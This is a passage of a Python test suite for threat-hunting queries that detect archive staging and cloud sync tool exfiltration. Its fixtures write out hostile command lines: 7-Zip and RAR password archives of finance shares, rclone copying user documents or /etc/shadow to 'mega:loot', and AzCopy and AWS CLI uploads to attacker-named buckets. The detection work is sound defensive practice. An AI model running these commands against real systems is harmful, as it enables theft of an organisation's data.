    ("7z.exe", r"7z.exe a -pX \\nas\bk\d.7z D:\\", "VeeamAgent.exe", "7z.exe", None, None),
    ("7z.exe", r"7z.exe x C:\Windows\Temp\pkg.7z -oC:\Windows\Temp\pkg", "msiexec.exe", "7z.exe", None, None),
    ("tar.exe", r"tar.exe -xf C:\Users\amy\AppData\Local\Temp\p.tar -C C:\Users\amy\AppData\Local\Temp\p", "setup.exe", "bsdtar", None, None),
    ("tar.exe", r"tar -xf C:\Users\Public\x.tgz -C C:\ProgramData\x", "cmd.exe", "bsdtar", None, None),
    ("tar.exe", r"tar -tvf \\fs\share\a.tar", "cmd.exe", "bsdtar", None, None),
    ("tar.exe", r"tar xvf C:\Users\amy\Downloads\src.tar", "cmd.exe", "bsdtar", None, None),
    ("makecab.exe", r"makecab.exe /D CompressionType=LZX /D CompressionMemory=21 C:\Windows\Logs\CBS\CbsPersist_20261201.log C:\Windows\Logs\CBS\CbsPersist_20261201.cab", "TrustedInstaller.exe", "makecab.exe", None, None),
    ("powershell.exe", r'powershell -c "Expand-Archive -Path C:\Users\amy\Downloads\a.zip -DestinationPath C:\Users\Public\a"', "cmd.exe", "PowerShell.EXE", None, None),
    ("powershell.exe", r"powershell Compress-Archive -Path D:\proj\notes.txt -DestinationPath D:\proj\n.zip", "cmd.exe", "PowerShell.EXE", None, None),
    ("powershell.exe", r'powershell -c "Get-ChildItem C:\ProgramData\x"', "cmd.exe", "PowerShell.EXE", None, None),
    ("7z.exe", r"7z a D:\work\my-project\rel.7z D:\work\my-project\src", "cmd.exe", "7z.exe", None, None),
    ("rar.exe", r"rar a -p- D:\x\a.rar D:\x\src", "cmd.exe", "Rar.exe", None, None),
    ("7z.exe", r"7z a -mhe=off D:\a.7z D:\b", "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r"7z a C:\Users\amy\Documents\report.zip C:\Users\amy\Documents\report.docx", "cmd.exe", "7z.exe", None, None),
    ("tar.exe", r"tar -cvf D:\out\a.tar D:\src", "cmd.exe", "bsdtar", None, None),  # -v is verbose, not a volume size
    ("7z.exe", r"7z a D:\dl\pkg.7z D:\dl\setup.exe -v", "cmd.exe", "7z.exe", None, None),
    # tester findings: whole profiles, env-var / single-quoted / OneDrive user folders
    ("7z.exe", r"7z.exe a -r D:\x\o.7z C:\Users\bob", "cmd.exe", "7z.exe", MASS, "high"),
    ("7z.exe", r'"C:\Program Files\7-Zip\7z.exe" a -r D:\x\o.7z C:\Users\ -x!x', "cmd.exe", "7z.exe", MASS, "high"),
    ("7z.exe", r"7z.exe a D:\x\o.7z %USERPROFILE%\Documents", "cmd.exe", "7z.exe", MASS, "high"),
    ("powershell.exe", r'powershell -c "Compress-Archive -Path $env:USERPROFILE\Documents -DestinationPath D:\o.zip"', "cmd.exe", "PowerShell.EXE", MASS, "high"),
    ("powershell.exe", r"powershell -c Compress-Archive -Path 'C:\Users\bob\Documents' -DestinationPath 'D:\o.zip'", "cmd.exe", "PowerShell.EXE", MASS, "high"),
    ("7z.exe", r'7z.exe a D:\x\o.7z "C:\Users\bob\OneDrive - Contoso\Documents"', "cmd.exe", "7z.exe", MASS, "high"),
    ("7z.exe", r"7z.exe a D:\o.7z C:\Users\bob\Documents\Finance\q1.xlsx", "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r"7z.exe a C:\Users\bob\Desktop\o.7z C:\Users\bob\Music\x", "cmd.exe", "7z.exe", None, None),
    # forward slashes and MSYS /c/ paths
    ("tar.exe", r"tar.exe -czf C:/ProgramData/o.tgz C:/Users/bob/Documents", "cmd.exe", "bsdtar", MASS, "high"),
    ("tar.exe", r'"C:\Program Files\Git\usr\bin\tar.exe" -czf /c/ProgramData/o.tgz /c/Users/bob/Documents', "bash.exe", "tar.exe", MASS, "high"),
    ("tar.exe", r"tar.exe -czf /c/ProgramData/o.tgz D:/src", "bash.exe", "tar.exe", STAGE, "high"),
    ("7z.exe", r"7z.exe a D:\programdatax\o.7z D:\src", "cmd.exe", "7z.exe", None, None),
    # %windir% / %LOCALAPPDATA% temp, fractional -v, rar mf, ZipFileExtensions
    ("7z.exe", r"7z.exe a %windir%\Temp\o.7z E:\Finance", "cmd.exe", "7z.exe", STAGE, "high"),
    ("7z.exe", r"7z.exe a %LOCALAPPDATA%\Temp\o.7z E:\Finance", "cmd.exe", "7z.exe", STAGE, "high"),
    ("rar.exe", r"rar.exe a -r -v1.5g D:\x\o.rar E:\Finance", "cmd.exe", "Rar.exe", SPLIT, "high"),
    ("rar.exe", r"rar.exe mf -hpS3cr3t C:\ProgramData\o.rar \\fs01\finance", "cmd.exe", "Rar.exe", PW, "critical"),
    ("powershell.exe", r'powershell -c "Add-Type -A System.IO.Compression.FileSystem; $z=[IO.Compression.ZipFile]::Open(\"$env:TEMP\o.zip\",\"Create\"); [IO.Compression.ZipFileExtensions]::CreateEntryFromFile($z,\"C:\Users\bob\Documents\a.docx\",\"a.docx\")"', "cmd.exe", "PowerShell.EXE", STAGE, "high"),
    ("powershell.exe", r"""powershell -c "[IO.Compression.ZipFile]::OpenRead('C:\Users\Public\a.zip')" """, "cmd.exe", "PowerShell.EXE", None, None),
    # renamed PowerShell (OriginalFileName in OtherArchivers)
    ("winupd.exe", r'winupd.exe -c "Compress-Archive -Path \\fs01\finance -DestinationPath C:\ProgramData\o.zip"', "cmd.exe", "PowerShell.EXE", MASS, "high"),
    ("x.exe", r"x.exe -c Compress-Archive -Path \\fs01\hr -DestinationPath D:\h.zip", "cmd.exe", "pwsh.dll", MASS, "high"),
    # tar create mode is the token after the tar image, not after the archive name
    ("tar.exe", r"tar.exe -xf C:\Windows\Temp\agent.tar config", "cmd.exe", "bsdtar", None, None),
    ("tar.exe", r"tar -xf \\nas01\builds\release.tar src", "cmd.exe", "bsdtar", None, None),
    ("tar.exe", r'tar -tf "C:\Users\Public\pkg.tar" docs', "cmd.exe", "bsdtar", None, None),
    ("tar.exe", r"C:\Windows\System32\tar.exe -a -c -f C:\ProgramData\x.zip D:\src", "cmd.exe", "bsdtar", STAGE, "high"),
    # doubled backslash inside a local path is not UNC
    ("7z.exe", r'"C:\tools\\7z.exe" a "C:\tools\\out\logs.zip" "C:\tools\\logs\*"', "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r"7z a x.7z \\fs01\finance\*", "cmd.exe", "7z.exe", MASS, "high"),
    ("7z.exe", r'7z a x.7z "\\fs01\fin ance\q4"', "cmd.exe", "7z.exe", MASS, "high"),
    # the archiver's own image path is not a staging destination
    ("7z.exe", r'"C:\ProgramData\chocolatey\tools\7z.exe" a -tzip D:\reports\q4.zip D:\reports\q4\*', "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r'"C:\ProgramData\chocolatey\tools\7z.exe" a -pS3cret D:\hr\q4.7z D:\hr\q4\*', "cmd.exe", "7z.exe", PW, "high"),
    ("7z.exe", r"7z.exe a C:\ProgramData\x.7z D:\y", "cmd.exe", "7z.exe", STAGE, "high"),
    # drive root given as tar -C or -DestinationPath is not a whole-drive sweep
    ("tar.exe", r"tar -czf E:\backup\web.tgz -C C:\ inetpub\wwwroot", "cmd.exe", "bsdtar", None, None),
    ("powershell.exe", r'powershell.exe -c Compress-Archive -Path C:\inetpub\logs\LogFiles -DestinationPath "E:\"', "cmd.exe", "PowerShell.EXE", None, None),
    ("tar.exe", r"tar -czf D:\x.tgz C:\ ", "cmd.exe", "bsdtar", MASS, "high"),
    ("powershell.exe", r"powershell -c Compress-Archive -Path C:\ -DestinationPath D:\o.zip", "cmd.exe", "PowerShell.EXE", MASS, "high"),
    ("tar.exe", r"tar -czf D:\x.tgz -C \\fs01\finance .", "cmd.exe", "bsdtar", MASS, "high"),
    # fixer round: renamed tar, build parent with share/profile data, quoted 7z verbs, more variables and path forms
    ("svc.exe", r"C:\ProgramData\svc.exe -czf D:\o.tgz \\fs01\hr", "cmd.exe", "tar.exe", MASS, "high"),
    ("7z.exe", r"7z.exe a C:\ProgramData\out\loot.7z \\fs01\finance", "java.exe", "7z.exe", MASS, "high"),
    ("7z.exe", r"7z.exe a D:\x.7z \\fs01\dist\clients", "java.exe", "7z.exe", MASS, "high"),
    ("7z.exe", r"7z.exe a C:\app\target\x.7z C:\Users\alice\Documents", "java.exe", "7z.exe", MASS, "high"),
    ("7z.exe", r'"C:\Program Files\7-Zip\7z.exe" "a" "-tzip" "-pX" "D:\o.zip" "D:\data"', "cmd.exe", "7z.exe", PW, "high"),
    ("7z.exe", r'7z.exe -p"my pass" a D:\o.7z D:\data', "cmd.exe", "7z.exe", PW, "high"),
    ("7z.exe", r'"C:\Program Files\7-Zip\7z.exe" "x" "-pX" "D:\o.zip" "-oD:\data"', "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r"7z.exe a %ALLUSERSPROFILE%\o.7z D:\data", "cmd.exe", "7z.exe", STAGE, "high"),
    ("powershell.exe", r'powershell -c "Compress-Archive -Path D:\data -DestinationPath $env:ALLUSERSPROFILE\o.zip"', "cmd.exe", "PowerShell.EXE", STAGE, "high"),
    ("powershell.exe", r'powershell -c "Compress-Archive -Path $HOME\Documents -DestinationPath D:\o.zip"', "cmd.exe", "PowerShell.EXE", MASS, "high"),
    ("powershell.exe", r'powershell -c "Compress-Archive -Path D:\data -DestinationPath ${env:TEMP}\o.zip"', "cmd.exe", "PowerShell.EXE", STAGE, "high"),
    ("7z.exe", r"7z.exe a D:\o.7z \\?\UNC\fs01\finance", "cmd.exe", "7z.exe", MASS, "high"),
    ("tar.exe", r"tar -czf D:\backup\iislogs.tgz --directory C:\ inetpub\logs", "cmd.exe", "bsdtar", None, None),
    ("tar.exe", r"tar -czf D:\backup\proj.tgz -C C:\Users\bob source\repos\proj", "cmd.exe", "bsdtar", None, None),
    ("tar.exe", r"tar -czf /d/backup/proj.tgz -C ~/ projects/foo", "bash.exe", "bsdtar", None, None),
    ("7z.exe", r'"C:\Program Files\7-Zip\7z.exe" a -mx=5 \\nas01\backups\web01\iislogs-20261219.7z D:\inetpub\logs\LogFiles\W3SVC1\*.log', "cmd.exe", "7z.exe", None, None),
    ("powershell.exe", r'powershell.exe -NoProfile -Command "Compress-Archive -Path C:\ProgramData\Microsoft\IntuneManagementExtension\Logs\* -DestinationPath D:\Support\IME.zip"', "cmd.exe", "PowerShell.EXE", "Archive Touches Staging Path", "high"),
    # tester round 3: real OriginalFileNames of tar (bsdtar) and Windows PowerShell (PowerShell.EXE.MUI) when renamed
    ("svc.exe", r"svc.exe -czf C:\ProgramData\d.tgz \\fs01\finance", "cmd.exe", "bsdtar", MASS, "high"),
    ("up.exe", r"up.exe -c Compress-Archive D:\x C:\ProgramData\o.zip", "cmd.exe", "PowerShell.EXE.MUI", STAGE, "high"),
    ("tar.exe", r"tar.exe -xf C:\ProgramData\agent.tar config", "cmd.exe", "bsdtar", None, None),
    # a folder named users inside a repo is not a profile
    ("7z.exe", r"7z.exe a D:\out\site.7z D:\repos\webapp\src\users\controllers", "cmd.exe", "7z.exe", None, None),
    ("tar.exe", r"tar.exe -czf D:\out\api.tgz src/modules/users/models", "cmd.exe", "bsdtar", None, None),
    ("powershell.exe", r"powershell.exe -c Compress-Archive -Path .\app\users\routes -DestinationPath D:\rel\routes.zip", "cmd.exe", "PowerShell.EXE", None, None),
    ("7z.exe", r'7z.exe a D:\o.7z "%SystemDrive%\Users\bob"', "cmd.exe", "7z.exe", MASS, "high"),
    ("7z.exe", r"7z.exe a D:\o.7z C:\Users\ ", "cmd.exe", "7z.exe", MASS, "high"),
    # tar -f / CreateFromDirectory output on a NAS is not a sweep; a share source still is
    ("tar.exe", r"tar.exe -czf \\nas01\backups\logs.tgz D:\AppLogs", "cmd.exe", "bsdtar", None, None),
    ("powershell.exe", r"powershell.exe -c [IO.Compression.ZipFile]::CreateFromDirectory('D:\AppLogs', '\\nas01\backups\logs.zip')", "cmd.exe", "PowerShell.EXE", None, None),
    ("tar.exe", r"tar -czf C:\Windows\Temp\o.tgz \\fs\hr\x", "cmd.exe", "bsdtar", MASS, "high"),
    ("tar.exe", r"tar -cf C:\ProgramData\a.tar -C \\fs\share .", "cmd.exe", "bsdtar", MASS, "high"),
    ("rar.exe", r"rar.exe a -df D:\o.rar \\fs01\finance", "cmd.exe", "Rar.exe", MASS, "high"),  # rar -df takes no value
    # 7-Zip / rar exclusion switches name what is left out
    ("7z.exe", r"7z.exe a D:\Backup\src.7z D:\repos\app -xr!*.pdf -xr!*.docx", "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r"7z.exe a D:\out\x.7z D:\proj -x!build\*.pdf", "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r"7z.exe a D:\out\x.7z E:\mail\*.pst", "cmd.exe", "7z.exe", MASS, "high"),
    # fixer round 4: bare C:\Users / %USERPROFILE% / $env:USERPROFILE; one-letter CI folders are not a drive root
    ("7z.exe", r"7z.exe a -r D:\x\o.7z C:\Users", "cmd.exe", "7z.exe", MASS, "high"),
    ("7z.exe", r'7z.exe a -r D:\x\o.7z "C:\Users"', "cmd.exe", "7z.exe", MASS, "high"),
    ("rar.exe", r"rar a -r D:\x\o.rar C:\Users", "cmd.exe", "Rar.exe", MASS, "high"),
    ("tar.exe", r"tar -cf D:\x\o.tar C:\Users", "cmd.exe", "bsdtar", MASS, "high"),
    ("powershell.exe", r"powershell -c Compress-Archive -Path C:\Users -DestinationPath D:\x\o.zip", "cmd.exe", "PowerShell.EXE", MASS, "high"),
    ("7z.exe", r"7z a -xr!*.exe D:\x\o.7z C:\Users", "cmd.exe", "7z.exe", MASS, "high"),
    ("7z.exe", r"7z.exe a D:\x\o.7z %USERPROFILE%", "cmd.exe", "7z.exe", MASS, "high"),
    ("7z.exe", r'7z.exe a D:\x\o.7z "%USERPROFILE%"', "cmd.exe", "7z.exe", MASS, "high"),
    ("powershell.exe", r'powershell -c "Compress-Archive -Path $env:USERPROFILE -DestinationPath D:\x\o.zip"', "cmd.exe", "PowerShell.EXE", MASS, "high"),
    ("7z.exe", r"7z.exe a D:\x\o.7z %USERPROFILE%\AppData\x", "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r"7z.exe a D:\x\o.7z C:\UsersX", "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r"7z.exe a D:\x\o.7z D:\src\users\controllers", "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r"7z.exe a -tzip C:\agent\_work\1\a\users-svc.zip C:\agent\_work\1\s\users\*", "cmd.exe", "7z.exe", None, None),
    ("7z.exe", r"7z.exe a D:\x\o.7z C:\x\Users\Controllers", "cmd.exe", "7z.exe", None, None),
    # tar mode without a dash: the archive on a NAS is output, a share source still counts
    ("tar.exe", r"tar.exe cf \\nas01\bk\logs.tar C:\logs", "cmd.exe", "bsdtar", None, None),
    ("tar.exe", r'"C:\Windows\System32\tar.exe" cfv \\nas01\bk\logs.tar C:\logs', "cmd.exe", "bsdtar", None, None),
    ("tar.exe", r"tar.exe cf D:\o.tar \\fs01\hr", "cmd.exe", "bsdtar", MASS, "high"),
    ("tar.exe", r"tar.exe -czf D:\o.tgz shelf \\fs01\hr", "cmd.exe", "bsdtar", MASS, "high"),  # a member name ending in f is not a mode
    # only the output is cut out: an archiver started from a share keeps the share label, with or without the dash
    ("tar.exe", r"\\tsclient\c\tar.exe cf D:\x.tar D:\src", "cmd.exe", "bsdtar", MASS, "high"),
    ("tar.exe", r'"\\tsclient\c\my tools\tar.exe" cf D:\x.tar D:\src', "cmd.exe", "bsdtar", MASS, "high"),
    ("tar.exe", r"\\tsclient\c\tar.exe -cf D:\x.tar D:\src", "cmd.exe", "bsdtar", MASS, "high"),
    ("tar.exe", r"C:\Users\bob\Desktop\tar.exe cf \\nas01\b\x.tar D:\src", "cmd.exe", "bsdtar", None, None),
    # the long option --file names the output too
    ("tar.exe", r"tar --create --file=\\nas01\bk\logs.tar C:\logs", "cmd.exe", "bsdtar", None, None),
    ("tar.exe", r"tar -c --file \\nas01\bk\logs.tar C:\logs", "cmd.exe", "bsdtar", None, None),
    ("tar.exe", r"tar --create --file=D:\o.tar \\fs01\hr", "cmd.exe", "bsdtar", MASS, "high"),
]


def archive_kql(image, cmd, parent, orig, desc=""):
    """Emulate the archive-staging KQL hunt: tool lists, exclusions, create gates, first-match labels, severity."""
    kql = _read("kql/collection/archive-staging-before-exfil.kql")
    assert kql, "archive staging KQL hunt missing"
    rx = dict(re.findall(r'let (\w+Rx) = @"(.*)";', kql))
    sevenrar, others, excl, build = (_kql_list(kql, n) for n in ("SevenRarNames", "OtherArchivers", "ExcludedParents", "BuildParents"))
    f, o, p = image.lower(), orig.lower(), parent.lower()
    m = re.search(r'let RarDescription = "([^"]+)";', kql)
    rar_desc = bool(m) and desc.lower() == m.group(1).lower()  # console Rar.exe has no OriginalFileName
    sr = f in sevenrar or o in sevenrar or rar_desc
    gate = lambda name: [v.strip().strip('"').lower() for v in re.search(r'Img (?:=~|in~) \(?([^)\n]*?)\)?, ProcessCommandLine matches regex ' + name, kql).group(1).split(",")]
    _pin(kql,  # the rules below are copied by hand
        'Args = replace_regex(ProcessCommandLine, ImageTokenRx, "")',
        'Out = replace_regex(case(SevenRar, replace_regex(ProcessCommandLine, ArchiveTokenRx, @"\\1"),',
        'Img in~ ("tar.exe", "bsdtar"), replace_regex(ProcessCommandLine, TarFileArgRx, @"\\1 "), ProcessCommandLine), OutputArgRx, " ")',
        'Src = replace_regex(Out, DirArgRx, " ")',
        "Pwd = SevenRar and ProcessCommandLine matches regex PasswordRx",
        "Share = Out matches regex ShareRx",
        "UserData = Src matches regex MassDataRx or Src matches regex DriveRootRx",
        "Staging = Args matches regex StagingRx",
        "MassData = Share or UserData or Src matches regex DocTypesRx",
        "where not(InitiatingProcessFileName in~ (BuildParents) and ProcessCommandLine matches regex BuildOutputRx and not(Pwd or Share or UserData))")
    renamed_other = o in others  # base also keeps renamed tar/makecab/PowerShell
    img = o if renamed_other else f
    if not (sr or f in others or renamed_other) or p in excl:
        return None, None
    if sr:
        create = re.search(rx["SevenRarCreateRx"], cmd)
    elif img in gate("TarCreateRx"):
        create = re.search(rx["TarCreateRx"], cmd)
    elif img in gate("PsCreateRx"):
        create = re.search(rx["PsCreateRx"], cmd)
    else:
        create = True  # makecab / diantz only create cabinets
    if not create:
        return None, None
    out = re.sub(rx["ArchiveTokenRx"], r"\1", cmd) if sr else cmd
    if not sr and img in gate("TarCreateRx"):
        out = re.sub(rx["TarFileArgRx"], r"\1 ", out)
    out = re.sub(rx["OutputArgRx"], " ", out)
    src = re.sub(rx["DirArgRx"], " ", out)
    flags = {
        "Pwd": bool(sr and re.search(rx["PasswordRx"], cmd)),
        "Split": bool(re.search(rx["SplitRx"], cmd)),
        "Share": bool(re.search(rx["ShareRx"], out)),  # output archive token and -DestinationPath removed
        "UserData": bool(re.search(rx["MassDataRx"], src) or re.search(rx["DriveRootRx"], src)),  # also tar -C/--directory removed
        "DocTypes": bool(re.search(rx["DocTypesRx"], src)),
        "Staging": bool(re.search(rx["StagingRx"], re.sub(rx["ImageTokenRx"], "", cmd))),
        "Renamed": (o in sevenrar or rar_desc) and f not in sevenrar,
    }
    flags["MassData"] = flags["Share"] or flags["UserData"] or flags["DocTypes"]
    if p in build and re.search(rx["BuildOutputRx"], cmd) and not (flags["Pwd"] or flags["Share"] or flags["UserData"]):
        return None, None
    block = re.search(r"Signal = case\((.*?)\"\"\)", kql, re.S).group(1)
    label = next((lbl for flag, lbl in re.findall(r'(\w+), "([^"]+)"', block) if flags[flag]), None)
    if not label:
        return None, None
    assert 'iff(Pwd and (MassData or Staging), "critical", "high")' in kql
    return label, "critical" if flags["Pwd"] and (flags["MassData"] or flags["Staging"]) else "high"


def test_archive_staging_kql():
    for image, cmd, parent, orig, want, sev in ARCHIVE_CASES:
        got, got_sev = archive_kql(image, cmd, parent, orig)
        assert (got is None) if want is None else (got and want in got and got_sev == sev), (cmd, got, got_sev, want, sev)
    # the build-parent exclusion only applies to build output folders: the same parent archiving Documents still hits
    assert archive_kql("7z.exe", r"7z.exe a D:\x.7z C:\Users\bob\Documents\*", "MSBuild.exe", "7z.exe")[0]
    assert archive_kql("7z.exe", r"7z.exe a -tzip D:\agent\_work\1\s\build\docs.zip D:\agent\_work\1\s\docs\*.pdf", "cmd.exe", "7z.exe")[0]
    # console Rar.exe has an empty OriginalFileName: matched by its FileDescription
    rar = "Command line RAR"
    assert archive_kql("r.exe", r"r.exe a -hpQwe123 -v200m C:\ProgramData\d.rar \\fs01\finance", "cmd.exe", "", rar) == ("Password-Protected or Header-Encrypted Archive", "critical")
    assert archive_kql("r.exe", r"r.exe a D:\x\d.rar D:\y", "cmd.exe", "", rar) == ("Renamed Archiver", "high")
    assert archive_kql("Rar.exe", r"Rar.exe a D:\x\d.rar D:\y", "cmd.exe", "", rar) == (None, None)
    assert archive_kql("r.exe", r"r.exe x D:\x\d.rar D:\y", "cmd.exe", "", rar) == (None, None)


# ---------- T1567.002 cloud sync tool exfiltration (CQL) ----------
def cql_pipeline(rel, ev):
    """Run one event through a CQL hunt's filter lines and case blocks (first match wins, unmatched dropped).
    Clauses are split on ' | '; supports Field=/re/i, Field!=/re/i, Field="v", X := "v", X := Y, replace(...), format(..., field=[F], as=X), !in(...)."""
    ev = dict(ev)

    def clause(parts):
        for part in parts:
            part = part.strip()
            if part in ("", "*"):
                continue
            m = re.fullmatch(r'(\w+)(!?)=/(.*)/(i?)', part)
            if m:
                if bool(re.search(py(m[3]), ev.get(m[1], ""), re.I if m[4] else 0)) == bool(m[2]):
                    return False
                continue
            m = re.fullmatch(r'!in\(field="(\w+)", values=\[(.*)\]\)', part)
            if m:
                if ev.get(m[1], "").lower() in [v.lower() for v in re.findall(r'"([^"]*)"', m[2])]:
                    return False
                continue
            m = re.fullmatch(r'(\w+)="([^"]*)"', part)
            if m:
                if ev.get(m[1]) != m[2]:
                    return False
                continue
            m = re.fullmatch(r'(\w+) := "([^"]*)"', part)
            if m:
                ev[m[1]] = m[2]
                continue
            m = re.fullmatch(r'(\w+) := (\w+)', part)
            if m:
                ev[m[1]] = ev.get(m[2], "")
                continue
            m = re.fullmatch(r'replace\("((?:[^"\\]|\\.)*)", with="([^"]*)", field=(\w+)(?:, as=(\w+))?\)', part)
            if m:  # CQL string literal: \\ is one backslash; as= defaults to the input field
                ev[m[4] or m[3]] = re.sub(m[1].replace("\\\\", "\\"), m[2], ev.get(m[3], ""))
                continue
            m = re.fullmatch(r'format\("([^"]*)", field=\[(\w+)\], as=(\w+)\)', part)
            if m:
                ev[m[3]] = m[1].replace("%s", ev[m[2]])
                continue
            raise AssertionError(f"unparsed CQL clause: {part}")
        return True

    src = _read(rel)
    assert src, f"{rel} missing"
    lines = [l for l in src.splitlines() if l.strip() and not l.strip().startswith("//")]
    i = 1  # line 0 is the #event_simpleName scope
    while i < len(lines):
        l = lines[i].strip()
        if l.startswith("| groupBy"):
            break
        if l == "| case {":
            j = lines.index("}", i)
            for cl in lines[i + 1:j]:
                saved = dict(ev)
                if clause(cl.strip().rstrip(";").split(" | ")):
                    break
                ev = saved
            else:
                return None
            i = j + 1
            continue
        if not clause([l[1:]]):
            return None
        i += 1
    return ev


CLOUD_EXFIL = "cql/exfiltration/cloud-sync-tool-exfil.cql"
WIN = "\\Device\\HarddiskVolume3"
SYS32 = WIN + "\\Windows\\System32\\"
CLOUD_EXFIL_CASES = [  # (ImageFileName, CommandLine, ParentBaseFileName, GrandParentBaseFileName, expected Signal or None)
    # rclone by name, Windows and Linux
    (WIN + r"\Tools\rclone\rclone.exe", r'rclone.exe copy "C:\Users\bob\Documents" mega:loot', "cmd.exe", "explorer.exe", "rclone"),
    (WIN + r"\Tools\rclone-v1.68.2-windows-amd64\rclone.exe", r'"C:\Tools\rclone.exe" sync \\fs01\finance$ remote:fin -q', "powershell.exe", "", "rclone"),
    ("/usr/bin/rclone", "rclone copy /srv/data s3remote:bucket/path", "bash", "sshd", "rclone"),
    ("/usr/bin/rclone", "rclone move /home/u/docs 'my remote':", "bash", "", "rclone"),
    ("/usr/bin/rclone", "rclone copyto /etc/shadow ftp1:/x/s.txt", "sh", "", "rclone"),
    ("/usr/bin/rclone", 'rclone config create mega1 mega user a@b.c pass x', "bash", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", 'rclone.exe config create "exf" sftp host=1.2.3.4 user=u', "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", "rclone.exe config create pc pcloud", "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", r"rclone.exe copy C:\data :mega:loot", "cmd.exe", "", "rclone"),  # connection strings
    ("/usr/bin/rclone", 'rclone copy /srv ":sftp,host=203.0.113.9,user=u:/x"', "bash", "", "rclone"),
    ("/usr/bin/rclone", "rclone sync /srv gdrive,shared_with_me:x", "bash", "", "rclone"),
    # rclone from staging paths
    (WIN + r"\Users\Public\rclone.exe", r"rclone.exe copy C:\Shares mega:x --transfers 16", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\ProgramData\rc\rclone.exe", r"rclone.exe sync D:\HR mega:hr", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Users\amy\AppData\Local\Temp\rclone.exe", r"rclone copy C:\x wasabi:b", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    ("/tmp/.x/rclone", "/tmp/.x/rclone copy /var/www mega:www", "bash", "", "rclone (Staging Path or Renamed)"),
    ("/dev/shm/sync", "/dev/shm/sync copy /opt/db s3:bkt -P --include *.sql", "bash", "", "rclone (Staging Path or Renamed)"),
    # renamed rclone, identified by command-line shape
    (WIN + r"\Windows\svchost32.exe", r'svchost32.exe copy "\\fs01\share" mega:share --config C:\Windows\rc.conf --transfers 20', "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Tools\winupd.exe", r"winupd.exe copy D:\ remote:x --ignore-existing --multi-thread-streams 8", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Tools\x.exe", r"x.exe sync C:\Users dst:u --max-age 30d --no-check-certificate", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Tools\x.exe", r"x.exe copy C:\Users dst:u --auto-confirm", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Tools\x.exe", r'x.exe copy C:\Users "dst:u" --include "*.pdf" --progress', "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    ("/opt/x/kworker", "kworker copy /data r2:b --checkers=32", "bash", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Tools\x.exe", "x.exe config create m mega user u pass p", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    # MEGAcmd
    (SYS32 + "cmd.exe", r'cmd /c "C:\Users\bob\AppData\Local\MEGAcmd\mega-put.bat" C:\loot.7z /exf', "powershell.exe", "", "MEGAcmd"),
    (SYS32 + "cmd.exe", r"cmd /c mega-login user@x.com Passw0rd", "powershell.exe", "", "MEGAcmd"),
    (WIN + r"\Users\bob\AppData\Local\MEGAcmd\MEGAcmdServer.exe", "MEGAcmdServer.exe", "mega-login.bat", "", "MEGAcmd"),
    (WIN + r"\Users\bob\AppData\Local\MEGAcmd\MEGAclient.exe", "MEGAclient.exe put C:\\x.zip /", "cmd.exe", "", "MEGAcmd"),
    ("/usr/bin/mega-cmd-server", "mega-cmd-server", "bash", "", "MEGAcmd"),
    ("/bin/bash", "/bin/bash /usr/bin/mega-put /tmp/a.tgz /up", "bash", "", "MEGAcmd"),
    # restic to external repositories
    ("/usr/bin/restic", "restic -r s3:s3.us-east-1.amazonaws.com/bkt backup /srv", "bash", "", "restic"),
    ("/usr/local/bin/restic", "restic --repo sftp:u@203.0.113.9:/r backup /home", "sh", "", "restic"),
    (WIN + r"\Tools\restic_0.17.3_windows_amd64.exe", r"restic_0.17.3_windows_amd64.exe backup C:\Users --repo=rest:https://x.example:8000/", "cmd.exe", "", "restic"),
    ("/tmp/r", "/tmp/r -r b2:bkt:p backup /var", "bash", "", "restic (Staging Path or Renamed)"),
    # AzCopy upload with a SAS
    (WIN + r"\Tools\azcopy.exe", r'azcopy.exe copy "C:\Users\bob\Documents" "https://evil.blob.core.windows.net/c?sv=2022-11-02&ss=b&sig=abc" --recursive', "cmd.exe", "", "AzCopy"),
    (WIN + r"\Tools\azcopy.exe", r'azcopy cp C:\a.zip "https://acct.blob.core.windows.net/c/a.zip?sp=rw&st=2023-05-24T01:13:55Z&se=2023-05-24T09:13:55Z&spr=https&sv=2022-11-02&sr=b&sig=x"', "cmd.exe", "", "AzCopy"),
    ("/usr/local/bin/azcopy", "azcopy sync /data 'https://a.dfs.core.windows.net/fs?sv=2021&sig=y'", "bash", "", "AzCopy"),
    (WIN + r"\Users\Public\az.exe", r'az.exe copy D:\x "https://a.blob.core.windows.net/c?sv=1&sig=z"', "cmd.exe", "", "AzCopy (Staging Path or Renamed)"),
    # AWS CLI and gsutil uploads
    (WIN + r"\Program Files\Amazon\AWSCLIV2\aws.exe", r'"C:\Program Files\Amazon\AWSCLIV2\aws.exe" s3 cp C:\Users\bob\Documents s3://exf-bkt/ --recursive', "cmd.exe", "", "AWS CLI"),
    ("/usr/local/aws-cli/v2/current/dist/aws", "aws s3 sync /var/lib/mysql s3://x/db --endpoint-url https://s3.wasabisys.com", "bash", "", "AWS CLI"),
    ("/usr/bin/python3", "/usr/bin/python3 /usr/bin/aws s3 cp - s3://b/dump.sql", "bash", "", "AWS CLI"),
    ("/usr/bin/python3", "python3 /usr/lib/google-cloud-sdk/platform/gsutil/gsutil -m cp -r /home gs://exf", "bash", "", "gsutil"),
    (WIN + r"\Python\python.exe", r'python.exe "C:\sdk\gsutil.py" cp -I gs://exf', "cmd.exe", "", "gsutil"),
    # CI exclusion only by CI parent/grandparent; a web server parent still hits
